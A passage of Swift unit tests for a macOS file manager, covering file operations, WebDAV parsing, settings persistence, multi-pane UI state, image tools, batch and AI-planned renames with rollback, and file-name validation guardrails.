            #expect(optimized.diagnostics.prefetchedKeys == query.requiredResourceKeys)
            #expect(optimized.diagnostics.visitedItemCount >= 5000)
            #expect(optimized.diagnostics.hydratedEntryCount == 20)

            let baselineKeyRequests = optimized.diagnostics.visitedItemCount * FileService.standardResourceKeys.count
            #expect(optimized.diagnostics.totalPrefetchKeyRequests < baselineKeyRequests)
            #expect(baselineElapsed >= 0 && optimizedElapsed >= 0)
        }
    }

    // MARK: - 5. UndoService & SyncCompareService

    @Test("UndoService undo and redo file rename")
    func undoRedoFileRename() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        guard case .success(let orig) = FileService.createNewFile(at: dir, name: "draft.txt"),
            case .success(let renamed) = FileService.rename(url: orig, to: "final.txt")
        else {
            Issue.record("setup failed")
            return
        }

        let undo = UndoService()
        undo.record(.renames([(orig, renamed)], label: "重命名"))
        #expect(undo.canUndo)

        if case .failure(let err) = undo.undo() {
            Issue.record(Comment(rawValue: err.message))
            return
        }
        #expect(FileManager.default.fileExists(atPath: orig.path))
        #expect(!FileManager.default.fileExists(atPath: renamed.path))
        #expect(undo.canRedo)

        if case .failure(let err) = undo.redo() {
            Issue.record(Comment(rawValue: err.message))
            return
        }
        #expect(FileManager.default.fileExists(atPath: renamed.path))
    }

    @Test("SyncCompareService dual-pane comparison")
    func syncCompareService() {
        let t1 = Date(timeIntervalSince1970: 1000)
        let t2 = Date(timeIntervalSince1970: 2000)
        let left = [
            FileEntry(url: URL(fileURLWithPath: "/L/common.txt"), isDirectory: false, fileSize: 10, modificationDate: t2),
            FileEntry(url: URL(fileURLWithPath: "/L/leftOnly.txt"), isDirectory: false, fileSize: 10, modificationDate: t1),
        ]
        let right = [
            FileEntry(url: URL(fileURLWithPath: "/R/common.txt"), isDirectory: false, fileSize: 20, modificationDate: t1),
            FileEntry(url: URL(fileURLWithPath: "/R/rightOnly.txt"), isDirectory: false, fileSize: 10, modificationDate: t1),
        ]

        let onlyL = SyncCompareService.compare(left: left, right: right, criterion: .onlyInLeft)
        #expect(onlyL.leftSelection == [URL(fileURLWithPath: "/L/leftOnly.txt")])
        #expect(onlyL.rightSelection.isEmpty)

        let newerL = SyncCompareService.compare(left: left, right: right, criterion: .newerInLeft)
        #expect(newerL.leftSelection == [URL(fileURLWithPath: "/L/common.txt")])

        let diff = SyncCompareService.compare(left: left, right: right, criterion: .different)
        #expect(diff.leftSelection == [URL(fileURLWithPath: "/L/common.txt")])
        #expect(diff.rightSelection == [URL(fileURLWithPath: "/R/common.txt")])
    }

    // MARK: - 6. TaskQueue Concurrency Pump

    @MainActor
    @Test("TaskQueue pumps queued tasks beyond maxConcurrent")
    func taskQueuePumpsBeyondMaxConcurrent() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let q = TaskQueue.shared
        q.clearFinished()
        q.maxConcurrent = 2

        for i in 0..<4 {
            q.enqueueCustom(kind: .copy, title: "Task \(i)", destination: dir) {
                Thread.sleep(forTimeInterval: 0.04)
                return .success(())
            }
        }
        // Poll up to 3s until all 4 finish cleanly
        for _ in 0..<60 {
            if q.activeCount == 0 { break }
            try await Task.sleep(for: .milliseconds(50))
        }
        #expect(q.activeCount == 0)
        #expect(q.tasks.count == 4)
        q.clearFinished()
    }

    // MARK: - 7. WebDAV XML Parser & SettingsStore

    @Test("WebDAV PROPFIND XML response parser")
    func webDAVXMLParser() {
        let xml = """
            <?xml version="1.0" encoding="utf-8"?>
            <D:multistatus xmlns:D="DAV:">
              <D:response>
                <D:href>/dav/</D:href>
                <D:propstat><D:prop><D:resourcetype><D:collection/></D:resourcetype></D:prop></D:propstat>
              </D:response>
              <D:response>
                <D:href>/dav/Projects/</D:href>
                <D:propstat><D:prop><D:displayname>Projects</D:displayname><D:resourcetype><D:collection/></D:resourcetype></D:prop></D:propstat>
              </D:response>
              <D:response>
                <D:href>/dav/readme.md</D:href>
                <D:propstat><D:prop><D:displayname>readme.md</D:displayname><D:getcontentlength>4096</D:getcontentlength><D:resourcetype/></D:prop></D:propstat>
              </D:response>
            </D:multistatus>
            """
        let base = URL(string: "https://files.example.com/dav/")!
        let parsed = NetworkService.parseWebDAVMultiStatus(data: Data(xml.utf8), requestURL: base)
        #expect(parsed.count == 2)
        #expect(parsed[0].name == "Projects")
        #expect(parsed[0].isDirectory)
        #expect(parsed[1].name == "readme.md")
        #expect(!parsed[1].isDirectory)
        #expect(parsed[1].fileSize == 4096)
    }

    @Test("SettingsStore round-trip persistence")
    func settingsStoreRoundTrip() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        var s = UserSettings()
        s.themePreset = .abyssal
        s.appearanceMode = .dark
        s.density = .spacious
        s.bookmarks.append(SavedBookmark(title: "Code", path: "/tmp"))
        s.setPanePath("/Applications", at: 1)

        let url = dir.appendingPathComponent("settings.json")
        #expect(SettingsStore.save(s, to: url))
        let loaded = SettingsStore.load(from: url)
        #expect(loaded.themePreset == .abyssal)
        #expect(loaded.appearanceMode == .dark)
        #expect(loaded.density == .spacious)
        #expect(loaded.bookmarks.first?.title == "Code")
        #expect(loaded.lastPanePaths[safe: 1] == "/Applications")
    }

    // MARK: - 8. AppState Tabs, Multi-Pane Independence & Stash Shelf

    @MainActor
    @Test("AppState tab lifecycle, independent multi-pane URLs, and stash shelf")
    func appStateTabsLayoutsAndStash() throws {
        let dir1 = try makeTempDir()
        let dir2 = try makeTempDir()
        defer {
            try? FileManager.default.removeItem(at: dir1)
            try? FileManager.default.removeItem(at: dir2)
        }

        let state = AppState.shared
        let savedSettings = state.settings
        defer {
            state.updateSettings { $0 = savedSettings }
            state.clearStash()
        }

        let tab = state.addTab(url: dir1, layout: .single, activate: true)
        #expect(tab.activePane?.currentURL.path == dir1.path)
        #expect(tab.displayTitle == dir1.lastPathComponent)

        state.setActiveTabLayout(.quartered)
        let qTab = state.activeTab
        #expect(qTab?.layout == .quartered)
        #expect(qTab?.panes.count == 4)

        if let secondPaneID = qTab?.panes[safe: 1]?.id {
            state.updatePane(id: secondPaneID) { $0.currentURL = dir2 }
        }
        state.setActiveTabLayout(.single)
        state.setActiveTabLayout(.vertical)
        #expect(state.activeTab?.panes[safe: 1]?.currentURL.path == dir2.path)

        state.duplicateTab(id: tab.id)
        #expect(state.tabs.count >= 2)
        if let dupID = state.activeTabID {
            state.togglePinTab(id: dupID)
            #expect(state.activeTab?.isPinned == true)
            state.closeTab(id: dupID, force: true)
        }
        state.closeTab(id: tab.id, force: true)

        let e1 = FileEntry(url: dir1, isDirectory: true)
        state.addToStash([e1, e1])
        #expect(state.stashEntries.count == 1)
        state.removeFromStash(id: e1.id)
        #expect(state.stashEntries.isEmpty)
    }

    // MARK: - 9. SidebarView Programmatic Selection Re-entrancy Guard

    @MainActor
    @Test("SidebarView highlightMatching and setNodes do not fire onSelectNode callbacks")
    func sidebarProgrammaticHighlightDoesNotTriggerSelectionCallback() {
        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: 240, height: 400))

        let child1 = SidebarNode(id: "loc-1", kind: .location, title: "Tmp", iconName: "folder", path: "/tmp")
        let child2 = SidebarNode(id: "loc-2", kind: .location, title: "Var", iconName: "folder", path: "/var")
        let section = SidebarNode(id: "sec-test", kind: .section, title: "Test", children: [child1, child2])

        var callbackCount = 0
        sidebar.onSelectNode = { _ in callbackCount += 1 }
        sidebar.setNodes([section])
        sidebar.layoutSubtreeIfNeeded()

        sidebar.highlightMatching(path: "/tmp")
        sidebar.setNodes([section])
        sidebar.highlightMatching(path: "/var")
        sidebar.highlightMatching(path: "/nonexistent/gotoo-test-path")

        #expect(callbackCount == 0)

        let scroll = sidebar.subviews.compactMap { $0 as? NSScrollView }.first
        let outline = scroll?.documentView as? NSOutlineView
        #expect(scroll != nil)
        #expect(outline != nil)
        if let scroll, let outline {
            #expect(!scroll.hasHorizontalScroller)
            #expect(scroll.horizontalScrollElasticity == .none)
            #expect(scroll.contentView is VerticalOnlyClipView)
            let clamped = scroll.contentView.constrainBoundsRect(NSRect(x: 42, y: 0, width: scroll.contentSize.width, height: scroll.contentSize.height))
            #expect(clamped.origin.x == 0)
            #expect(outline.frame.width <= scroll.contentSize.width + 0.5)

            #expect(outline.isItemExpanded(section))
            sidebar.toggleSectionExpansion(section)
            #expect(!outline.isItemExpanded(section))
            sidebar.toggleSectionExpansion(section)
            #expect(outline.isItemExpanded(section))
        }
    }

    @MainActor
    @Test("FileListView locks horizontal scroll and keeps visible column widths within viewport bounds")
    func fileListFitsViewportWithoutHorizontalOverflow() {
        let original = AppState.shared.settings
        defer {
            AppState.shared.replaceSettings(original)
            SettingsStore.save(original)
        }

        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 520, height: 320))
        let scroll = listView.subviews.compactMap { $0 as? NSScrollView }.first
        let table = scroll?.documentView as? NSTableView
        #expect(scroll != nil)
        #expect(table != nil)
        guard let scroll, let table else { return }

        #expect(!scroll.hasHorizontalScroller)
        #expect(scroll.horizontalScrollElasticity == .none)
        #expect(scroll.contentView is VerticalOnlyClipView)
        let clamped = scroll.contentView.constrainBoundsRect(NSRect(x: 35, y: 0, width: 260, height: 240))
        #expect(clamped.origin.x == 0)

        for autoClose in [true, false] {
            AppState.shared.updateSettings { s in
                s.visibleListColumns = ["name", "size", "kind", "date", "availability", "sizeOnDisk"]
                s.autoCloseListColumns = autoClose
            }
            for width in [CGFloat(260), CGFloat(520), CGFloat(900)] {
                listView.frame = NSRect(x: 0, y: 0, width: width, height: 320)
                listView.syncColumnsFromSettings()
                listView.layoutSubtreeIfNeeded()
                let visibleSum = table.tableColumns.filter { !$0.isHidden }.reduce(CGFloat(0)) { $0 + $1.width }
                #expect(visibleSum <= scroll.contentSize.width + 0.5)
                #expect(table.frame.width <= scroll.contentSize.width + 0.5)
            }
        }
    }

    // MARK: - 10. Streaming Copy, Conflicts, Glob Hidden Patterns, Text Preview & Metadata

    @Test("Streaming copy tracks exact bytes, preserves permissions, and cleans up on cancel")
    func streamingCopyAndCancellation() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let src = dir.appendingPathComponent("payload.bin")
        let payload = Data(repeating: 0x5A, count: 600_000)
        try payload.write(to: src)
        _ = FileService.setPOSIXPermissions(0o750, for: src)

        let dst = dir.appendingPathComponent("copied.bin")
        final class Counter: @unchecked Sendable {
            let lock = NSLock()
            var bytes: Int64 = 0
        }
        let counter = Counter()
        let res = FileService.copyItemWithProgress(
            from: src,
            to: dst,
            isCancelled: { false },
            onBytesCopied: { delta in
                counter.lock.withLock { counter.bytes += delta }
            }
        )
        if case .failure(let err) = res {
            Issue.record("streaming copy failed: \(err.message)")
            return
        }
        #expect(counter.bytes == 600_000)
        #expect((try Data(contentsOf: dst)) == payload)
        #expect(FileService.readPOSIXPermissions(for: dst) == 0o750)

        let cancelledDst = dir.appendingPathComponent("cancelled.bin")
        let cancelRes = FileService.copyItemWithProgress(
            from: src,
            to: cancelledDst,
            isCancelled: { true },
            onBytesCopied: { _ in }
        )
        if case .success = cancelRes {
            Issue.record("expected cancellation failure")
        }
        #expect(!FileManager.default.fileExists(atPath: cancelledDst.path))
    }

    @Test("Conflict detection, custom hidden glob filter, and text snippet preview")
    func conflictsHiddenGlobsAndTextSnippet() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let sub = dir.appendingPathComponent("dest")
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        let f1 = dir.appendingPathComponent("keep.swift")
        let f2 = dir.appendingPathComponent("temp_01.tmp")
        let existing = sub.appendingPathComponent("keep.swift")
        try Data("print(\"hi\")\nline2\n".utf8).write(to: f1)
        try Data("old".utf8).write(to: existing)
        try Data("junk".utf8).write(to: f2)

        let conflicts = FileService.detectConflicts(sources: [f1, f2], destination: sub)
        #expect(conflicts.count == 1)
        #expect(conflicts.first?.source.lastPathComponent == "keep.swift")

        #expect(FileService.matchesGlob("temp_01.tmp", pattern: "*.tmp"))
        #expect(FileService.matchesGlob("build_a", pattern: "build_?"))
        #expect(!FileService.matchesGlob("keep.swift", pattern: "*.tmp"))

        let filtered = FileService.loadEntries(at: dir, showHidden: false, customHiddenPatterns: ["*.tmp"])
        #expect(filtered.contains(where: { $0.name == "keep.swift" }))
        #expect(!filtered.contains(where: { $0.name == "temp_01.tmp" }))

        let unhidden = FileService.loadEntries(at: dir, showHidden: true, customHiddenPatterns: ["*.tmp"])
        #expect(unhidden.contains(where: { $0.name == "temp_01.tmp" }))

        let snippet = FileService.readTextSnippet(for: f1)
        #expect(snippet?.lineCount == 3)
        #expect(snippet?.text.contains("print(\"hi\")") == true)

        let binURL = dir.appendingPathComponent("blob.bin")
        try Data([0x00, 0x01, 0x02, 0x00]).write(to: binURL)
        #expect(FileService.readTextSnippet(for: binURL) == nil)
    }

    @Test("POSIX permission formatting and Finder comment xattr round-trip")
    func posixPermissionsAndFinderComment() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let file = dir.appendingPathComponent("note.txt")
        try Data("abc".utf8).write(to: file)

        if case .failure(let err) = FileService.setPOSIXPermissions(0o754, for: file) {
            Issue.record("setPOSIXPermissions failed: \(err.message)")
            return
        }
        #expect(FileService.readPOSIXPermissions(for: file) == 0o754)
        #expect(FileService.formatPOSIXPermissions(0o754) == "rwxr-xr-- (754)")

        if case .failure(let err) = FileService.writeFinderComment("重要合同归档", for: file) {
            Issue.record("writeFinderComment failed: \(err.message)")
            return
        }
        #expect(FileService.readFinderComment(for: file) == "重要合同归档")

        _ = FileService.writeFinderComment("", for: file)
        #expect(FileService.readFinderComment(for: file).isEmpty)
    }

    // MARK: - 11. ImageToolsService (Metadata, Convert/Resize, Rotate/Flip)

    @Test("ImageToolsService reads metadata, converts/resizes JPEG, and rotates/flips PNG")
    func imageToolsServiceOperations() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let srcPNG = dir.appendingPathComponent("rect.png")
        guard
            let ctx = CGContext(
                data: nil, width: 40, height: 20, bitsPerComponent: 8, bytesPerRow: 0,
                space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue
            )
        else {
            Issue.record("Failed to allocate CGContext")
            return
        }
        ctx.setFillColor(red: 0.2, green: 0.6, blue: 0.9, alpha: 1)
        ctx.fill(CGRect(x: 0, y: 0, width: 40, height: 20))
        guard let cg = ctx.makeImage(),
            let dest = CGImageDestinationCreateWithURL(srcPNG as CFURL, UTType.png.identifier as CFString, 1, nil)
        else {
            Issue.record("Failed to create test PNG")
            return
        }
        CGImageDestinationAddImage(dest, cg, nil)
        #expect(CGImageDestinationFinalize(dest))

        let meta = ImageToolsService.metadata(for: srcPNG)
        #expect(meta?.width == 40)
        #expect(meta?.height == 20)

        let outJPG = dir.appendingPathComponent("scaled.jpg")
        if case .failure(let err) = ImageToolsService.convertImage(at: srcPNG, to: outJPG, format: .jpeg, maxDimension: 20, quality: 0.85) {
            Issue.record("convertImage failed: \(err.message)")
            return
        }
        let jpgMeta = ImageToolsService.metadata(for: outJPG)
        #expect(jpgMeta?.width == 20)
        #expect(jpgMeta?.height == 10)

        let rotRes = ImageToolsService.transformImage(at: srcPNG, transform: .rotateRight90, overwrite: true)
        if case .failure(let err) = rotRes {
            Issue.record("transformImage rotate failed: \(err.message)")
            return
        }
        let rotMeta = ImageToolsService.metadata(for: srcPNG)
        #expect(rotMeta?.width == 20)
        #expect(rotMeta?.height == 40)

        let flipRes = ImageToolsService.transformImage(at: srcPNG, transform: .flipHorizontal, overwrite: false)
        guard case .success(let flippedURL) = flipRes else {
            Issue.record("transformImage flip failed")
            return
        }
        #expect(ImageToolsService.metadata(for: flippedURL)?.width == 20)
    }

    // MARK: - 12. BatchRename Range Mode, Legacy Migration & WebDAV Requests

    @Test("BatchRenameRule range mode and legacy JSON backward compatibility")
    func batchRenameRangeAndLegacyDecode() throws {
        var rm = BatchRenameRule()
        rm.mode = .range
        rm.rangeAction = .remove
        rm.rangeStart = 4
        rm.rangeLength = 4
        #expect(rm.apply(to: "IMG_2026_photo.png", index: 0) == "IMG__photo.png")

        var keep = BatchRenameRule()
        keep.mode = .range
        keep.rangeAction = .keep
        keep.rangeFromEnd = true
        keep.rangeStart = 0
        keep.rangeLength = 5
        #expect(keep.apply(to: "IMG_2026_photo.png", index: 0) == "photo.png")

        // 旧版无 range 字段 JSON 兼容解码
        let legacyRuleJSON = #"{"mode":"序号","sequenceStart":10,"applyToExtension":false}"#
        let decodedRule = try JSONDecoder().decode(BatchRenameRule.self, from: Data(legacyRuleJSON.utf8))
        #expect(decodedRule.mode == .sequence)
        #expect(decodedRule.sequenceStart == 10)
        #expect(decodedRule.rangeLength == 3)

        let legacySettingsJSON = #"{"themePreset":"深海青岚","showHiddenFiles":true}"#
        let decodedSettings = try JSONDecoder().decode(UserSettings.self, from: Data(legacySettingsJSON.utf8))
        #expect(decodedSettings.themePreset == .abyssal)
        #expect(decodedSettings.showHiddenFiles)
        #expect(decodedSettings.defaultConflictPolicy == .ask)
        #expect(decodedSettings.maxConcurrentTasks == 2)
    }

    @Test("WebDAV request builder, SFTP path escaping, and SettingsStore export/import")
    func networkRequestsAndSettingsBackup() throws {
        let cfg = ServerConnectionConfig(name: "NAS", kind: .webdav, host: "nas.local", port: 5006, username: "alice", basePath: "/share", useTLS: true)
        let req = NetworkService.makeWebDAVRequest(
            method: "MOVE",
            config: cfg,
            remotePath: "/share/a.txt",
            password: "secret",
            headers: ["Destination": "https://nas.local:5006/share/b.txt"]
        )
        #expect(req?.httpMethod == "MOVE")
        #expect(req?.value(forHTTPHeaderField: "Authorization")?.hasPrefix("Basic ") == true)
        #expect(req?.value(forHTTPHeaderField: "Destination") == "https://nas.local:5006/share/b.txt")

        #expect(NetworkService.escapeSFTPPath("/my docs/a\"b.txt") == "\"/my docs/a\\\"b.txt\"")

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        var original = UserSettings()
        original.defaultConflictPolicy = .overwrite
        original.maxConcurrentTasks = 4
        original.customHiddenPatterns = ["*.bak", "dist"]
        let backupURL = dir.appendingPathComponent("backup.json")
        if case .failure(let err) = SettingsStore.exportJSON(original, to: backupURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let imported) = SettingsStore.importJSON(from: backupURL) else {
            Issue.record("importJSON failed")
            return
        }
        #expect(imported.defaultConflictPolicy == .overwrite)
        #expect(imported.maxConcurrentTasks == 4)
        #expect(imported.customHiddenPatterns == ["*.bak", "dist"])
    }

    // MARK: - 13. FileColumnsView & AppState Multi-Pane Helpers

    @MainActor
    @Test("FileColumnsView maintains ancestor column selection and AppState cycles/swaps panes")
    func columnsAndMultiPaneErgonomics() async throws {
        let dir = try makeTempDir()
        let sub = dir.appendingPathComponent("SubFolder")
        let inner = sub.appendingPathComponent("inside.txt")
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        try Data("ok".utf8).write(to: inner)

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 600, height: 320))
        let rootEntries = FileService.loadEntries(at: dir)
        colView.setEntries(rootEntries)
        colView.selectURLs([sub])
        await colView.waitForPendingColumnLoads()
        #expect(colView.columnSelectionCounts == [1, 0])
        #expect(colView.selectedEntries.first?.name == "SubFolder")

        let dir2 = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir2) }
        let state = AppState.shared
        let saved = state.settings
        defer { state.updateSettings { $0 = saved } }

        let tab = state.addTab(url: dir, layout: .vertical, activate: true)
        guard tab.panes.count >= 2 else {
            Issue.record("expected 2 panes")
            return
        }
        state.updatePane(id: tab.panes[1].id) { $0.currentURL = dir2 }
        let firstID = tab.panes[0].id
        let secondID = tab.panes[1].id
        #expect(state.activeTab?.activePaneID == firstID)

        state.cycleActivePane()
        #expect(state.activeTab?.activePaneID == secondID)
        state.cycleActivePane()
        #expect(state.activeTab?.activePaneID == firstID)

        state.swapFirstTwoPanes()
        #expect(state.activeTab?.panes[0].currentURL.path == dir2.path)
        #expect(state.activeTab?.panes[1].currentURL.path == dir.path)

        state.syncActiveFolderToOtherPane()
        #expect(state.activeTab?.panes[1].currentURL.path == state.activeTab?.panes[0].currentURL.path)

        state.closeTab(id: tab.id, force: true)
    }

    @MainActor
    @Test("setActivePane no-op avoids redundant emit and FileColumnsView setEntries preserves identical tree")
    func activePaneNoOpAndColumnsPreservesSelection() async throws {
        let dir = try makeTempDir()
        let sub = dir.appendingPathComponent("Alpha")
        defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 600, height: 320))
        let entries = FileService.loadEntries(at: dir)
        colView.setEntries(entries)
        colView.selectURLs([sub])
        await colView.waitForPendingColumnLoads()
        #expect(colView.columnSelectionCounts == [1, 0])

        // 传入相同条目列表不应重建或丢失 2 栏选中态
        colView.setEntries(entries)
        #expect(colView.columnSelectionCounts == [1, 0])
        #expect(colView.selectedEntries.first?.name == "Alpha")

        let state = AppState.shared
        let saved = state.settings
        defer { state.updateSettings { $0 = saved } }
        let tab = state.addTab(url: dir, layout: .single, activate: true)
        var fireCount = 0
        let obs = state.observe(.activeTab) { fireCount += 1 }
        defer { state.removeObserver(obs) }

        if let pid = state.activePane?.id {
            state.setActivePane(id: pid)
        }
        #expect(fireCount == 0)
        state.closeTab(id: tab.id, force: true)
    }

    @Test("AIPlanExecutor executes approved plan cleanly and rolls back via TransactionJournal")
    func aiPlanExecutorAndRollback() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let srcA = dir.appendingPathComponent("note_a.txt")
        let srcB = dir.appendingPathComponent("note_b.txt")
        let subDir = dir.appendingPathComponent("Docs", isDirectory: true)
        try Data("alpha".utf8).write(to: srcA)
        try Data("beta".utf8).write(to: srcB)

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("ai.sqlite"))
        let journal = TransactionJournal(database: db)

        let plan = AIActionPlan(
            origin: .intentOmnibar,
            title: "整理文稿",
            summary: "归入 Docs 目录并改名",
            operations: [
                AIFileOperation(kind: .createDirectory, destinationURL: subDir, rationale: "新建 Docs", isApproved: true),
                AIFileOperation(
                    kind: .move, sourceURL: srcA, destinationURL: subDir.appendingPathComponent("alpha.txt"), rationale: "归档 note_a", isApproved: true),
                AIFileOperation(
                    kind: .move, sourceURL: srcB, destinationURL: subDir.appendingPathComponent("beta.txt"), rationale: "未勾选应跳过", isApproved: false),
            ]
        )

        let report = AIPlanExecutor.execute(plan: plan, journal: journal)
        #expect(report.errors.isEmpty)
        #expect(report.succeededCount == 2)
        #expect(report.skippedCount == 1)
        #expect(FileManager.default.fileExists(atPath: subDir.appendingPathComponent("alpha.txt").path))
        #expect(FileManager.default.fileExists(atPath: srcB.path))

        guard let txID = report.transactionID else {
            Issue.record("Missing transaction ID")
            return
        }
        if case .failure(let err) = journal.rollback(transactionID: txID) {
            Issue.record("Rollback failed: \(err.message)")
        }
        #expect(FileManager.default.fileExists(atPath: srcA.path))
        #expect(!FileManager.default.fileExists(atPath: subDir.path))
    }

    @Test("BatchRenameRule aiSemantic mode and SettingsStore AISettings decode cleanly")
    func aiSemanticRenameAndSettingsCompatibility() throws {
        var rule = BatchRenameRule()
        rule.mode = .aiSemantic
        rule.aiPattern = "{YYYY}_{kind}_{topic}"
        let ref = Date(timeIntervalSince1970: 1_780_000_000)
        let renamed = rule.apply(to: "IMG_invoice_demo.pdf", index: 0, referenceDate: ref)
        #expect(renamed.hasSuffix(".pdf"))
        #expect(renamed.contains("_发票_"))

        // 旧版无 ai 字段 JSON 向后兼容
        let legacyJSON = #"{"showHiddenFiles": true, "maxConcurrentTasks": 4}"#
        let decoded = try JSONDecoder().decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(decoded.showHiddenFiles)
        #expect(decoded.maxConcurrentTasks == 4)
        #expect(decoded.ai.privacyMode == .strictLocal)
        #expect(decoded.ai.showFolderBrief)
    }

    @MainActor
    @Test("ViewMode includes spatial ⌘5 and SpatialCanvasView switches submodes cleanly")
    func spatialViewModeAndCanvas() throws {
        #expect(ViewMode.allCases.count == 5)
        #expect(ViewMode.spatial.toolTip.contains("⌘5"))

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let f1 = dir.appendingPathComponent("invoice_march.pdf")
        let f2 = dir.appendingPathComponent("design_hero.png")
        let f3 = dir.appendingPathComponent("Engine.swift")
        for u in [f1, f2, f3] {
            try Data("sample".utf8).write(to: u)
        }

        let entries = FileService.loadEntries(at: dir)
        let canvas = SpatialCanvasView(frame: NSRect(x: 0, y: 0, width: 720, height: 480))
        canvas.setEntries(entries, directory: dir)
        canvas.setSubmode(.smartClusters)
        canvas.selectURLs([f1])
        #expect(canvas.selectedEntries.count == 1)

        var materializedDirName: String?
        canvas.onMaterializeCluster = { cluster, _ in
            materializedDirName = cluster.suggestedFolderName
        }
        canvas.setSubmode(.relationMap)
        canvas.layoutSubtreeIfNeeded()
        #expect(materializedDirName == nil)
    }

    @Test("FileService isValidItemName, atomic overwrite, and case-only batch rename")
    func fileServiceHardening() throws {
        #expect(FileService.isValidItemName("hello.txt"))
        #expect(!FileService.isValidItemName(".."))
        #expect(!FileService.isValidItemName("."))
        #expect(!FileService.isValidItemName("a/b.txt"))
        #expect(!FileService.isValidItemName("a:b.txt"))
        #expect(!FileService.isValidItemName(":"))
        #expect(!FileService.isValidItemName(""))

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let src = dir.appendingPathComponent("src.txt")
        let targetDir = dir.appendingPathComponent("Target", isDirectory: true)
        try FileManager.default.createDirectory(at: targetDir, withIntermediateDirectories: true)
        try Data("new-content".utf8).write(to: src)
        let expectedCharError = FileService.invalidItemNameMessage(for: "bad:name.txt")
        if case .failure(let err) = FileService.rename(url: src, to: "bad:name.txt") {
            #expect(err.message == expectedCharError)
        } else {
            Issue.record("Expected FileService.rename to reject colon in filename")
        }
        if case .failure(let err) = FileService.rename(url: src, to: "bad/name.txt") {
            #expect(err.message == expectedCharError)
        } else {
            Issue.record("Expected FileService.rename to reject slash in filename")
        }
        let targetDst = targetDir.appendingPathComponent("src.txt")
        try Data("older".utf8).write(to: targetDst)
        if case .failure(let err) = FileService.copyURLs([src], to: targetDir, conflict: .overwrite) {
            Issue.record("Atomic overwrite failed: \(err.message)")
        }
        #expect(try String(contentsOf: targetDst, encoding: .utf8) == "new-content")

        // 大小写重命名 (README -> readme) 在 APFS 下仍能成功落盘
        let caseFile = dir.appendingPathComponent("Report.TXT")
        try Data("case".utf8).write(to: caseFile)
        let res = FileService.batchRename(mappings: [(source: caseFile, newName: "report.txt")])
        if case .failure(let err) = res {
            Issue.record("Case rename failed: \(err.message)")
        }
        #expect(FileManager.default.fileExists(atPath: dir.appendingPathComponent("report.txt").path))
    }

    @Test("FileService.inlineRenameGuardrailWarnings covers extension, leading-dot, folder, package, and case-only rules")
    func inlineRenameGuardrailPolicy() {
        let regularFile = FileEntry(url: URL(fileURLWithPath: "/tmp/report.txt"), isDirectory: false)
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: "report.md")
                == [.changingExtension(oldExtension: "txt", newExtension: "md")]
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: "report")
                == [.removingExtension(oldExtension: "txt")]
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: "Report.TXT").isEmpty
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: ".report.txt")
                == [.hidingWithLeadingDot(currentName: "report.txt", newName: ".report.txt")]
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: ".report.md")
                == [
                    .hidingWithLeadingDot(currentName: "report.txt", newName: ".report.md"),
                    .changingExtension(oldExtension: "txt", newExtension: "md"),
                ]
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: "report.rtf", skipExtensionGuardrail: true).isEmpty
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: regularFile, proposedName: ".report.rtf", skipExtensionGuardrail: true)
                == [.hidingWithLeadingDot(currentName: "report.txt", newName: ".report.rtf")]
        )

        let noExtFile = FileEntry(url: URL(fileURLWithPath: "/tmp/README"), isDirectory: false)
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: noExtFile, proposedName: "README.md")
                == [.addingExtension(newExtension: "md")]
        )

        let hiddenFile = FileEntry(url: URL(fileURLWithPath: "/tmp/.env"), isDirectory: false, isHidden: true)
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: hiddenFile, proposedName: ".env.local")
                == [.addingExtension(newExtension: "local")]
        )

        let plainFolder = FileEntry(url: URL(fileURLWithPath: "/tmp/Docs.2026"), isDirectory: true, isPackage: false)
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: plainFolder, proposedName: "Docs.2027").isEmpty
        )
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: plainFolder, proposedName: ".Docs.2026")
                == [.hidingWithLeadingDot(currentName: "Docs.2026", newName: ".Docs.2026")]
        )

        let packageEntry = FileEntry(url: URL(fileURLWithPath: "/tmp/Demo.app"), isDirectory: true, isPackage: true)
        #expect(
            FileService.inlineRenameGuardrailWarnings(for: packageEntry, proposedName: "Demo.bundle")
                == [.changingExtension(oldExtension: "app", newExtension: "bundle")]
        )
    }

    @MainActor
    @Test("MainWindowController inline rename prompts on extension and leading-dot changes, blocks colons, and reverts label on cancel")
